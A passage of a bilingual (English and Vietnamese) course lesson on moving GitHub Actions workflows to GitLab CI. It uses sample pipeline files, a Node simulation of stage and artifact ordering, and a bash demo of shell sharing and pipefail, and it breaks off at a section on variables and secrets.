<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab Runner) — on your machine you should see:</strong> under Build → Pipelines a new pipeline with three columns test, smoke, notify; each column starts only after the previous one is green; job <code>smoke</code> offers <code>smoke.log</code> for download; the log of <code>notify</code> shows it downloading the artifact of <code>smoke</code> before running its command. <strong>Done when:</strong> three jobs are green and <code>smoke.log</code> contains the line <code>SMOKE OK</code>. If a job is stuck in <em>pending</em>, check the tag <code>jgc-lab</code> and the runner status.</p></div>

<h3>cuongthai.com: when NOT to switch</h3>
<div class="note-ct"><p>cuongthai.com uses GitHub Actions for lint and typecheck, and deploys with the script <code>deploy-nha.sh</code>. Secrets live in an <code>.env</code> file on the VPS. The code is already on GitHub, so moving to GitLab CI now would solve no current pain; one VPS plus a script is still enough. GitLab CI is worth using when the code lives on GitLab (a client or company requires it), when you need to self-host, or when you want the registry and deployment environments in the same place as the code.</p></div>
<p>One thing worth carrying over: the two racing deploys on 03/07 and 06/07/2026 show that changing CI platform does not fix ordering by itself. Everywhere you must state what waits for what, and allow only one deploy at a time: <code>concurrency</code> on GitHub Actions, <code>resource_group</code> on GitLab CI (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a>).</p>

<h3>How companies do it</h3>
<ul>
<li><code>.gitlab-ci.yml</code> lives in the repository, changes go through merge requests and are reviewed like code.</li>
<li>Shared parts live in a template project or components, pinned by version in each repository.</li>
<li>Production secrets are protected variables with an environment scope; the production deploy runner is separate from the test runners.</li>
<li>Typical intern tasks: fix a red pipeline, add a scan job, move a workflow or a Jenkinsfile to <code>.gitlab-ci.yml</code>. First open the file, look for <code>include</code> and read the pulled-in files too, because the red job may not be defined in your repository.</li>
</ul>

<h3>What interviewers ask</h3>
<p><strong>Intern/fresher — "How do stages and needs differ?"</strong> Sample answer: stages split the pipeline into phases; jobs in one stage run in parallel and the next stage waits for the whole previous one. needs lets a job start as soon as exactly the jobs it depends on are done. <em>Follow-up:</em> "Where does a job without stage go?" (into <code>test</code>). <em>Common mistake:</em> saying jobs run in the order written in the file.</p>
<p><strong>Intern/fresher — "What do you watch for when moving a GitHub Actions workflow to GitLab?"</strong> Sample answer: ordering (needs becomes stages), no checkout, setup-node becomes image, artifacts downloaded automatically in later stages, script shares one shell, variable names change, merge requests need their own configuration (preferably rules). <em>Follow-up:</em> "Why can a green step turn red?" (pipefail). <em>Common mistake:</em> "only the YAML syntax changes".</p>
<p><strong>1–2 years — "GitLab does not call actions, so how do you reuse?"</strong> Sample answer: include (local, project, remote, template, component) together with extends; components have versions and inputs. <em>Follow-up:</em> "Why pin versions?" (if the other end changes, your pipeline changes without anyone reviewing it). <em>Common mistake:</em> calling a component a step inside a job.</p>
<p><strong>3+ years — "How do you stop a test job from reading production secrets?"</strong> Sample answer: protected variables, environment scope, protected branches, a dedicated production runner, short-lived tokens rather than long-lived keys. Also say that environment scope only selects the right variable; what blocks access is Protected plus protected branches. <em>Follow-up:</em> "Is masking enough?" (no, hiding logs does not stop a job from sending the value elsewhere). <em>Common mistake:</em> treating "not printed in the log" as safe.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Create <code>jgc-lab/b61</code>, save <code>port-voi.gitlab-ci.yml</code>, <code>.gitlab-ci.yml</code> and <code>01-ke-hoach.mjs</code>, run the two <code>node</code> commands above.</li>
<li>Add <code>dependencies: []</code> to job <code>notify</code> in <code>.gitlab-ci.yml</code>, run again and read the <code>notify</code> line. Once read, delete the <code>dependencies: []</code> line.</li>
<li>Delete the <code>stage: notify</code> line of job <code>notify</code> and run again. Guess first which stage it jumps into, then compare. Put the line back afterwards.</li>
<li>Run <code>02-shell.sh</code>, then change <code>false | cat</code> on the <code>bash -e</code> line to a lone <code>false</code> and explain the result.</li>
<li>If your runner is ready: push the branch <code>thu-6-1</code> as shown above.</li>
</ol>
<p><strong>Done when:</strong> step 2 prints <code>notify &lt;- không có gì</code>; step 3 prints <code>stage test: test + notify</code>; in step 4 the line "bash -e: đi tiếp" disappears and the exit code is 1, and you can say it is because <code>-e</code> stops right at the failing command.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">pipeline</span><span class="v">One run of all the jobs produced from the configuration for one event.</span></div>
<div class="kv"><span class="k">stage</span><span class="v">A group of jobs that run in parallel; the next group waits for it.</span></div>
<div class="kv"><span class="k">script</span><span class="v">The command list every ordinary job must have.</span></div>
<div class="kv"><span class="k">runner</span><span class="v">The program that asks GitLab for a job and runs it.</span></div>
<div class="kv"><span class="k">artifact</span><span class="v">A file a job keeps for later jobs or for people to download.</span></div>
<div class="kv"><span class="k">include</span><span class="v">Merges other configuration files into the pipeline.</span></div>
<div class="kv"><span class="k">component</span><span class="v">Versioned pipeline configuration that accepts parameters.</span></div>
<div class="kv"><span class="k">protected variable</span><span class="v">Exists only in pipelines of protected branches or tags.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>A workflow becomes <code>.gitlab-ci.yml</code>, a job stays a job, a runner stays a runner, <code>runs-on</code> becomes <code>tags</code>.</li>
<li>Default ordering follows <code>stages</code>; a job without a stage lands in <code>test</code>.</li>
<li>Later stages download earlier artifacts automatically unless you narrow it with <code>dependencies</code> or <code>needs</code>.</li>
<li><code>before_script</code> and <code>script</code> share one shell, <code>after_script</code> is separate; the runner enables <code>pipefail</code> when the shell supports it.</li>
<li>Project variables reach every job by default, so secrets need protection and an environment scope.</li>
<li>Reuse with <code>include</code> and components, and pin versions as you pin actions.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/migration/github_actions/" target="_blank" rel="noopener">
  <span class="lc-ico">🔁</span>
  <span class="lc-body"><span class="lc-title">GitLab — Migrate from GitHub Actions</span><span class="lc-sub">The official mapping; use it to double-check your port.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax reference</span><span class="lc-sub">Look up stages, needs, dependencies, include.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Protected variables, environment scope, and the shell context of script.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">🛡</span>
  <span class="lc-body"><span class="lc-title">GitHub Advisory — CVE-2025-30066</span><span class="lc-sub">The tj-actions/changed-files incident: why pulled-in code must be pinned.</span></span>
</a>
<p>For the CI/CD concepts themselves see the <a href="/courses/github-actions">GitHub Actions</a> course.</p>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 6 · Bài 6.1 · Từ GitHub Actions sang GitLab CI</span>
<h2>GitLab CI gần GitHub Actions hơn Jenkins, nhưng thứ tự, tệp và biến đi theo mặc định khác</h2>
<p class="lead">Bài này trả lời: đã biết GitHub Actions thì cần đổi những gì trong đầu để đọc được một <code>.gitlab-ci.yml</code>. Học xong bạn port được một workflow nhỏ, và chỉ ra được năm chỗ một bản port "nhìn giống" lại chạy khác: thứ tự stage, artifact, shell, biến và bí mật, merge request.</p>

<p>Tình huống tuần đầu thực tập: dự án của khách nằm trên GitLab. Mentor bảo: "pipeline bên GitHub của em có test và smoke, làm lại y như vậy ở đây". Cả hai nền đều dùng YAML (một kiểu tệp cấu hình thụt lề), đều có chữ <code>job</code>. Vì giống nhau nên bạn dễ chép nguyên thói quen sang, và đó là chỗ sai.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-0-2-bon-tang">GitHub Actions 0.2 — Workflow, job, bước, runner</a>: workflow là tệp YAML; mỗi job là một ranh giới máy, không chia sẻ tệp nếu bạn không chuyển đi; các bước trong job chạy lần lượt và dừng ở lỗi đầu tiên. Bài này không giảng lại bốn ý đó, chỉ đặt chúng cạnh GitLab CI.</p></div>

<h3>Liên tưởng: bảng phân công ở xưởng</h3>
<p>Hãy tưởng tượng một xưởng có <strong>bảng phân công</strong> treo ở cửa. <code>.gitlab-ci.yml</code> là tờ kế hoạch trong ngày. <strong>stage</strong> (chặng) là một ca làm. <strong>job</strong> là một phiếu việc ghim lên bảng. <strong>runner</strong> (máy nhận việc) là công nhân thời vụ: họ <em>tự đến bảng</em> hỏi có phiếu nào hợp tay nghề không, làm xong thì nộp kết quả. Việc ca sau chỉ được ghim ra khi mọi phiếu của ca trước đã xong tốt.</p>
<p>Người quen GitHub Actions sẽ thấy runner rất thân: <a href="/courses/github-actions/learn?lessonSlug=ga-13-1-runner-hoat-dong">bài 13.1</a> bên đó cũng dạy runner kéo việc về. Cái lạ là <em>ca làm</em>.</p>

<h3>Thẻ mười phút: cái gì thành cái gì</h3>
<table>
<thead><tr><th>GitHub Actions</th><th>GitLab CI</th><th>Khác ở đâu</th></tr></thead>
<tbody>
<tr><td>nhiều tệp trong <code>.github/workflows/</code></td><td>một tệp <code>.gitlab-ci.yml</code> ở gốc repo</td><td>Đường dẫn đổi được trong Settings của project. Muốn tách tệp thì dùng <code>include</code>.</td></tr>
<tr><td>workflow run</td><td>pipeline (một lần chạy cả dây chuyền)</td><td>Chữ <em>workflow</em> trong GitLab là một khoá khác: <code>workflow:rules</code>, quyết định có tạo pipeline không.</td></tr>
<tr><td>job</td><td>job (khoá cấp ngoài cùng của tệp)</td><td>Không có khoá cha <code>jobs:</code>.</td></tr>
<tr><td><code>steps</code> / <code>run:</code></td><td><code>script:</code> (danh sách lệnh)</td><td>Một shell cho cả danh sách. Xem phần dưới.</td></tr>
<tr><td>runner</td><td>runner</td><td>Cùng ý: máy nhận việc.</td></tr>
<tr><td><code>runs-on</code></td><td><code>tags</code></td><td>Runner phải có đủ mọi tag job đòi.</td></tr>
<tr><td><code>needs</code></td><td><code>stages</code>, và <code>needs</code> khi muốn đi tắt</td><td>Thứ tự mặc định đi theo stage.</td></tr>
<tr><td><code>actions/checkout</code></td><td>không cần viết</td><td>Runner tự lấy mã trước <code>script</code>.</td></tr>
<tr><td><code>actions/setup-node</code></td><td><code>image: node:22</code></td><td>Chọn ảnh container (khuôn máy đã cài sẵn công cụ) thay vì cài công cụ. Có tác dụng với runner chạy job bằng container (Docker, Kubernetes).</td></tr>
<tr><td><code>env</code></td><td><code>variables</code></td><td>Gần một-một.</td></tr>
<tr><td><code>secrets.X</code></td><td>CI/CD variables (đặt trên giao diện)</td><td>Job thấy sẵn, không cần khai trong tệp.</td></tr>
<tr><td><code>on:</code> và <code>if:</code></td><td><code>rules</code>, <code>workflow:rules</code></td><td>Sẽ học kỹ ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-4-rules">bài 6.4</a>.</td></tr>
<tr><td><code>uses:</code></td><td><code>include</code>, template, component</td><td>Ghép <em>cấu hình</em>, không gọi một bước.</td></tr>
<tr><td><code>upload-artifact</code> / <code>download-artifact</code></td><td><code>artifacts</code></td><td>Tải lên phải khai; tải về là tự động.</td></tr>
<tr><td><code>outputs</code> / <code>$GITHUB_OUTPUT</code></td><td><code>artifacts:reports:dotenv</code></td><td>Ghi <code>KEY=value</code> vào một tệp, khai tệp đó là báo cáo dotenv; job sau nhận thành biến môi trường.</td></tr>
<tr><td><code>continue-on-error: true</code></td><td><code>allow_failure: true</code></td><td>Job hỏng nhưng không chặn stage sau, không làm đỏ pipeline.</td></tr>
<tr><td><code>if: always()</code> / <code>if: failure()</code> ở cấp job</td><td><code>when: always</code> / <code>when: on_failure</code></td><td>Mặc định job không chạy khi stage trước đỏ.</td></tr>
<tr><td><code>concurrency:</code></td><td><code>resource_group:</code></td><td>Các job cùng nhóm xếp hàng, mỗi lúc một job chạy (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a>).</td></tr>
</tbody>
</table>
<p>Còn vài cặp bạn sẽ gặp sau, chỉ cần nhận mặt: <code>strategy.matrix</code> ↔ <code>parallel:matrix</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">bài 7.1</a>), <code>cache</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">bài 7.2</a>), <code>services</code> và huỷ pipeline cũ bằng <code>interruptible</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">bài 7.5</a>), <code>environment</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a>). Giới hạn thời gian cũng đổi: job GitLab theo thiết lập của project, mặc định 60 phút; ghi đè bằng khoá <code>timeout</code>.</p>

<h3>Đường đi của một lần push</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">push</span><span class="lz-d">GitLab đọc .gitlab-ci.yml (kèm mọi tệp được include) của commit đó.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">tạo pipeline</span><span class="lz-d">Các job được xếp vào stage. Job của stage đầu ở trạng thái pending (chờ nhận).</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">runner hỏi việc</span><span class="lz-d">Runner gọi đi tới GitLab, nhận job khớp tag.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">chạy job</span><span class="lz-d">Lấy mã, tải artifact, chạy before_script + script, rồi after_script.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">stage kế</span><span class="lz-d">Chỉ mở khi stage trước xong tốt, trừ job có needs hoặc điều kiện riêng.</span></div>
</div>
<p><code>before_script</code> là các lệnh chuẩn bị chạy trước <code>script</code>; <code>after_script</code> chạy sau cùng. Chi tiết hai khoá này ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">bài 6.2</a>, còn các loại runner ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">bài 6.3</a>.</p>
<p><strong>Về việc lấy mã.</strong> Không cần <code>checkout</code>, nhưng bản lấy về thường là bản <em>nông</em> (shallow clone: chỉ vài commit gần nhất). Theo tài liệu, project mới tạo có độ sâu mặc định 20. Lệnh cần cả lịch sử (ví dụ tính số phiên bản từ tag) thì đặt biến <code>GIT_DEPTH: "0"</code>.</p>

<h3>stages: một lời "needs" ngầm</h3>
<p>Ở GitHub Actions, không viết <code>needs</code> thì các job chạy song song (đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-2-2-needs">bài 2.2</a>). Ở GitLab, mỗi job thuộc một stage. Job cùng stage chạy song song. Job stage sau <em>ngầm chờ tất cả</em> job của các stage trước. Một job hỏng thì stage sau không khởi động.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">stage test</span><span class="lz-v">mọi job trong tầng này chạy cùng lúc nếu đủ runner</span></div>
<div class="lz-layer"><span class="lz-k">stage smoke</span><span class="lz-v">chờ CẢ tầng test xong tốt (ngầm "needs: tất cả job phía trên")</span></div>
<div class="lz-layer"><span class="lz-k">stage notify</span><span class="lz-v">chờ cả test lẫn smoke</span></div>
</div>
<p>Hai mặc định phải thuộc lòng. Không khai <code>stages</code> thì GitLab dùng <code>.pre</code>, <code>build</code>, <code>test</code>, <code>deploy</code>, <code>.post</code>. Job không ghi <code>stage</code> thì vào <code>test</code>. Đây là bản port "vội" của một workflow ba job nối đuôi nhau bằng <code>needs</code>. Workflow gốc, tệp <code>ci.yml</code> (đã qua actionlint, công cụ soát lỗi workflow):</p>
<pre><code class="language-yaml">name: ci
on: [push]
permissions:
  contents: read
env:
  PORT: "3000"
jobs:
  test:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
      - run: ./ci/test.sh
  smoke:
    needs: test
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
      - run: ./ci/smoke.sh &gt; smoke.log 2&gt;&amp;1
      - uses: actions/upload-artifact@v4
        if: always()
        with:
          name: smoke-log
          path: smoke.log
  notify:
    needs: smoke
    runs-on: ubuntu-24.04
    steps:
      - run: echo "pipeline xong"</code></pre>
<p>Người viết chép lệnh sang, bỏ <code>needs</code> vì "GitLab chạy theo thứ tự mà". Tệp <code>port-voi.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">default:
  image: node:22
  tags: [jgc-lab]

test:
  script:
    - ./ci/test.sh

smoke:
  script:
    - ./ci/smoke.sh &gt; smoke.log 2&gt;&amp;1
  artifacts:
    when: always
    paths: [smoke.log]
    expire_in: 1 week

notify:
  script:
    - echo "pipeline xong"</code></pre>
<p>Cú pháp YAML hoàn toàn ổn. Nhưng thứ tự thì mất. Để nhìn thấy, tạo thư mục <code>jgc-lab/b61</code> và lưu chương trình <code>01-ke-hoach.mjs</code> vào đó. Cần Node 22 trở lên và gói <code>js-yaml</code> đã cài ở <code>jgc-lab</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>). Chương trình là <em>mô phỏng</em> vài quy tắc trong tài liệu, không phải GitLab:</p>
<pre><code class="language-javascript">// MÔ PHỎNG kế hoạch chạy: job nào cùng đợt, job nào nhận artifact của ai.
// Dùng: node 01-ke-hoach.mjs &lt;tệp .gitlab-ci.yml&gt;
import fs from 'node:fs';
import yaml from 'js-yaml';

const tep = process.argv[2] ?? '.gitlab-ci.yml';
const y = yaml.load(fs.readFileSync(tep, 'utf8'));
console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (stages, needs, dependencies)');
console.log(&#96;tệp: &#36;{tep}&#96;);

const danhRieng = ['stages', 'default', 'variables', 'include', 'workflow'];
const stages = ['.pre', ...(y.stages ?? ['build', 'test', 'deploy']), '.post'];
const jobs = Object.entries(y)
  .filter(([ten]) =&gt; !danhRieng.includes(ten) &amp;&amp; !ten.startsWith('.'))
  .map(([ten, j]) =&gt; ({ ten, ...j, stage: j.stage ?? 'test' })); // không ghi stage =&gt; "test"

for (const s of stages) {
  const trong = jobs.filter((j) =&gt; j.stage === s);
  if (!trong.length) continue;
  console.log(&#96;stage &#36;{s}: &#36;{trong.map((j) =&gt; j.ten).join(' + ')}&#36;{trong.length &gt; 1 ? '   (chạy CÙNG LÚC nếu đủ runner)' : ''}&#96;);
}
console.log('artifact mỗi job tự tải về:');
for (const j of jobs) {
  const truoc = jobs.filter((k) =&gt; stages.indexOf(k.stage) &lt; stages.indexOf(j.stage));
  const needs = j.needs?.map((n) =&gt; (typeof n === 'string' ? { job: n } : n));
  let nguon = needs
    ? needs.filter((n) =&gt; n.artifacts !== false).map((n) =&gt; jobs.find((k) =&gt; k.ten === n.job))
    : truoc;
  if (j.dependencies) nguon = nguon.filter((k) =&gt; j.dependencies.includes(k.ten));
  const tepNhan = nguon.flatMap((k) =&gt; (k.artifacts?.paths ?? []).map((p) =&gt; &#96;&#36;{p} (của &#36;{k.ten})&#96;));
  console.log(&#96;  &#36;{j.ten.padEnd(7)}&lt;- &#36;{tepNhan.join(', ') || 'không có gì'}&#96;);
}</code></pre>
<p>Bản sửa, tệp <code>.gitlab-ci.yml</code>, khai thứ tự bằng ba stage:</p>
<pre><code class="language-yaml">stages: [test, smoke, notify]

default:
  image: node:22
  tags: [jgc-lab]

variables:
  PORT: "3000"

test:
  stage: test
  script:
    - ./ci/test.sh

smoke:
  stage: smoke
  script:
    - ./ci/smoke.sh &gt; smoke.log 2&gt;&amp;1
  artifacts:
    when: always
    paths: [smoke.log]
    expire_in: 1 week

notify:
  stage: notify
  script:
    - echo "pipeline xong"</code></pre>
<p>Chạy hai lần, mỗi lần một tệp:</p>
<pre><code class="language-bash">node 01-ke-hoach.mjs port-voi.gitlab-ci.yml
node 01-ke-hoach.mjs .gitlab-ci.yml</code></pre>
<p>Output thật trên máy soạn (macOS arm64, Node 26.8.1):</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (stages, needs, dependencies)
tệp: port-voi.gitlab-ci.yml
stage test: test + smoke + notify   (chạy CÙNG LÚC nếu đủ runner)
artifact mỗi job tự tải về:
  test   &lt;- không có gì
  smoke  &lt;- không có gì
  notify &lt;- không có gì
MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (stages, needs, dependencies)
tệp: .gitlab-ci.yml
stage test: test
stage smoke: smoke
stage notify: notify
artifact mỗi job tự tải về:
  test   &lt;- không có gì
  smoke  &lt;- không có gì
  notify &lt;- smoke.log (của smoke)</div>
<p>Nửa đầu: cả ba job rơi vào <code>test</code> và chạy cùng lúc. "pipeline xong" có thể được in ra khi test còn đang chạy. Nếu job thứ ba là deploy thay vì một câu <code>echo</code>, bạn vừa deploy mã chưa kiểm. Mô phỏng bỏ qua <code>rules</code>, số runner rảnh và thời lượng.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "viết theo thứ tự nào thì chạy theo thứ tự đó".</strong> Thứ tự viết job trong tệp không quyết định gì. Chỉ <code>stages</code> và <code>needs</code> quyết định. Cách tránh: luôn khai <code>stages</code>, mỗi job ghi <code>stage</code>, và trước khi merge thì mở đồ thị pipeline xem job nào đứng cùng cột.</p></div>
<p><strong>Nếu muốn một job không chờ hết ca thì sao?</strong> Đó là lúc dùng <code>needs</code>: "món A xong thì làm món B ngay". Job có <code>needs</code> chạy khi các job được nêu đã xong, kể cả cùng stage. Mô phỏng thời gian của hai kiểu bạn đã chạy ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-8-bat-dau-tai-day">bài mở đầu</a>; thiết kế DAG (đồ thị phụ thuộc không có vòng) để dành cho bài 7.1.</p>

<h3>Artifact: GitHub bắt bạn tải, GitLab tự tải hộ</h3>
<p>Nhìn nửa sau của output: <code>notify</code> nhận <code>smoke.log</code> dù tệp không yêu cầu. Theo mặc định, job tải về <em>mọi</em> artifact (tệp kết quả được giữ lại) của các job ở stage trước. Bên GitHub, không viết <code>download-artifact</code> thì không có gì.</p>
<table>
<thead><tr><th>Bạn viết trong job nhận</th><th>Job nhận được artifact của</th></tr></thead>
<tbody>
<tr><td>không viết gì</td><td>mọi job ở các stage trước</td></tr>
<tr><td><code>dependencies: []</code></td><td>không job nào</td></tr>
<tr><td><code>dependencies: [smoke]</code></td><td>chỉ <code>smoke</code></td></tr>
<tr><td><code>needs: [smoke]</code></td><td>chỉ các job nêu trong <code>needs</code></td></tr>
</tbody>
</table>
<p>Hai chi tiết nữa. Artifact mặc định chỉ được tải lên khi job <em>thành công</em>; muốn giữ log của lần hỏng thì thêm <code>when: always</code>, giống <code>if: always()</code> ở bản gốc. Và <code>expire_in</code> đặt hạn xoá, để đĩa không đầy dần. Tài liệu cũng khuyên không dùng chung <code>needs</code> với <code>dependencies</code> trong một job.</p>

<h3>Ba chỗ hay vướng khi port: chuyển giá trị, chạy khi đỏ, một deploy một lúc</h3>
<p>Bốn dòng cuối của thẻ mười phút dễ hiểu hơn khi nằm chung một tệp. Tên và lệnh dưới đây là ví dụ:</p>
<pre><code class="language-yaml">stages: [build, test, deploy, notify]

build:
  stage: build
  script:
    - echo "APP_VERSION=1.4.$CI_PIPELINE_IID" &gt; build.env
  artifacts:
    reports:
      dotenv: build.env

audit:
  stage: test
  script:
    - npm audit
  allow_failure: true

deploy:
  stage: deploy
  script:
    - echo "deploy $APP_VERSION"
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
  environment: production
  resource_group: production

notify_failure:
  stage: notify
  script:
    - echo "pipeline hong"
  when: on_failure</code></pre>
<p>(Đoạn này chưa chạy trên GitLab; mới chỉ đọc lại cú pháp YAML bằng js-yaml.)</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">build</span><span class="lz-t">ghi giá trị</span><span class="lz-d">Ghi APP_VERSION=... vào build.env, nộp làm báo cáo dotenv.</span></div>
<div class="lz-step"><span class="lz-k">test</span><span class="lz-t">audit được phép đỏ</span><span class="lz-d">npm audit hỏng thì pipeline vẫn đi tiếp.</span></div>
<div class="lz-step"><span class="lz-k">deploy</span><span class="lz-t">đọc giá trị, xếp hàng</span><span class="lz-d">Thấy biến APP_VERSION; chờ nếu một deploy khác đang giữ nhóm production.</span></div>
<div class="lz-step"><span class="lz-k">notify</span><span class="lz-t">chỉ khi có lỗi</span><span class="lz-d">Chạy khi ít nhất một job ở stage trước hỏng.</span></div>
</div>
<p><strong>Chuyển giá trị.</strong> Bên GitHub bạn ghi vào <code>$GITHUB_OUTPUT</code>, khai <code>outputs</code> cho job rồi đọc <code>needs.build.outputs.…</code>. Bên GitLab không phải khai gì ở job nhận: mặc định nó nhận biến dotenv của mọi job ở các stage trước. Nếu job nhận có <code>needs</code> hoặc <code>dependencies</code> thì chỉ nhận từ các job được nêu; <code>dependencies: []</code> là không nhận gì. Biến loại này không dùng được trong <code>rules</code>, và người xem pipeline có thể đọc được tệp, nên đừng để bí mật trong đó.</p>
<p><strong>Chạy khi đỏ.</strong> Job <code>notify</code> trong bản sửa (<code>.gitlab-ci.yml</code> ba stage) chỉ chạy khi các stage trước xong tốt. Muốn luôn báo thì thêm <code>when: always</code>; chỉ báo lúc hỏng thì <code>when: on_failure</code>. Job hỏng mà có <code>allow_failure: true</code> không được tính là lỗi, nên không kích hoạt <code>on_failure</code>. Ở ví dụ trên, <code>audit</code> đỏ một mình thì <code>notify_failure</code> không chạy.</p>
<p><strong>Một deploy một lúc.</strong> <code>resource_group: production</code> làm các job cùng tên nhóm, kể cả thuộc pipeline khác nhau, phải chờ nhau. Khác một điểm: mặc định GitHub chỉ giữ một lượt đang chờ trong nhóm và huỷ lượt chờ cũ hơn, còn GitLab cho các job chờ đến lượt và mặc định không hứa chạy theo thứ tự tạo (chế độ <code>unordered</code>). <code>interruptible</code> là chuyện khác: huỷ pipeline cũ đã thừa. Thứ tự và cách chọn chế độ học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a>.</p>

<h3>script: một shell, không phải mỗi bước một shell</h3>
<p>Bên GitHub, mỗi bước chạy trong tiến trình riêng; <code>cd</code> hay <code>export</code> ở bước trước không còn ở bước sau. Bên GitLab, <code>before_script</code> và <code>script</code> được nối lại, chạy trong <em>một</em> shell. <code>after_script</code> thì chạy trong shell tách hẳn.</p>
<p>Thêm một khác biệt về cờ shell. Trên Linux, bước <code>run:</code> không khai <code>shell</code> chạy bằng <code>bash -e {0}</code>, tức là không có <code>pipefail</code> (cờ làm cả chuỗi lệnh nối bằng <code>|</code> bị tính là hỏng khi một lệnh ở giữa hỏng). Mã nguồn GitLab Runner thì bật <code>errexit</code>, và bật <code>pipefail</code> nếu shell hỗ trợ. Tệp <code>02-shell.sh</code> cho thấy cả hai điểm bằng bash thật:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Cùng ba dòng lệnh, hai cách chạy. KHÔNG phải runner thật: chỉ là bash trên máy bạn.
set -uo pipefail
goc="$(mktemp -d "$PWD/tam-sh.XXXXXX")"
trap 'rm -rf "$goc"' EXIT
mkdir "$goc/web"
cd "$goc" || exit 1

b1='cd web; export MOI_TRUONG=staging'
# shellcheck disable=SC2016 # cố ý: để shell CON mới thay biến
b2='echo "thu muc: $(basename "$PWD") | MOI_TRUONG=&#36;{MOI_TRUONG:-trong}"'

echo "== Kiểu GitHub Actions: mỗi run: là một tiến trình shell mới"
bash -e -c "$b1"
bash -e -c "$b2" | sed "s/$(basename "$goc")/thu-muc-goc/"

echo "== Kiểu GitLab CI: before_script + script nối vào MỘT shell"
bash -e -c "$b1
$b2"

echo "== after_script của GitLab: lại là shell mới"
bash -e -c "$b2" | sed "s/$(basename "$goc")/thu-muc-goc/"

echo "== Lệnh hỏng nằm trước dấu |"
bash -e -c 'false | cat; echo "bash -e: đi tiếp"'
echo "mã thoát: $?"
bash -eo pipefail -c 'false | cat; echo "bash -eo pipefail: đi tiếp"'
echo "mã thoát: $?"</code></pre>
<p>Chạy bằng <code>chmod +x 02-shell.sh &amp;&amp; ./02-shell.sh</code> (Windows: dùng WSL):</p>
<div class="out">== Kiểu GitHub Actions: mỗi run: là một tiến trình shell mới
thu muc: thu-muc-goc | MOI_TRUONG=trong
== Kiểu GitLab CI: before_script + script nối vào MỘT shell
thu muc: web | MOI_TRUONG=staging
== after_script của GitLab: lại là shell mới
thu muc: thu-muc-goc | MOI_TRUONG=trong
== Lệnh hỏng nằm trước dấu |
bash -e: đi tiếp
mã thoát: 0
mã thoát: 1</div>
<p>Hai dòng cuối: cùng một lệnh hỏng trước dấu <code>|</code>, <code>bash -e</code> đi tiếp với mã 0, còn bật <code>pipefail</code> thì dừng với mã 1. Vậy một bước đang xanh trên GitHub có thể đỏ khi sang GitLab. Thường đó là tin tốt: lỗi vốn đã có, nay mới lộ. Phần mã thoát đã đo ở <a href="/courses/github-actions/learn?lessonSlug=ga-2-4-buoc-ma-thoat">GitHub Actions 2.4</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "after_script sẽ dùng được biến mình vừa export".</strong> Không. Nó là shell mới: biến export, alias, hàm khai trong <code>script</code> không đi theo. Cách tránh: cần chuyển giá trị thì ghi ra tệp trong thư mục dự án rồi đọc lại, hoặc khai ở <code>variables</code>.</p></div>

<h3>Biến và bí mật: job thấy sẵn</h3>
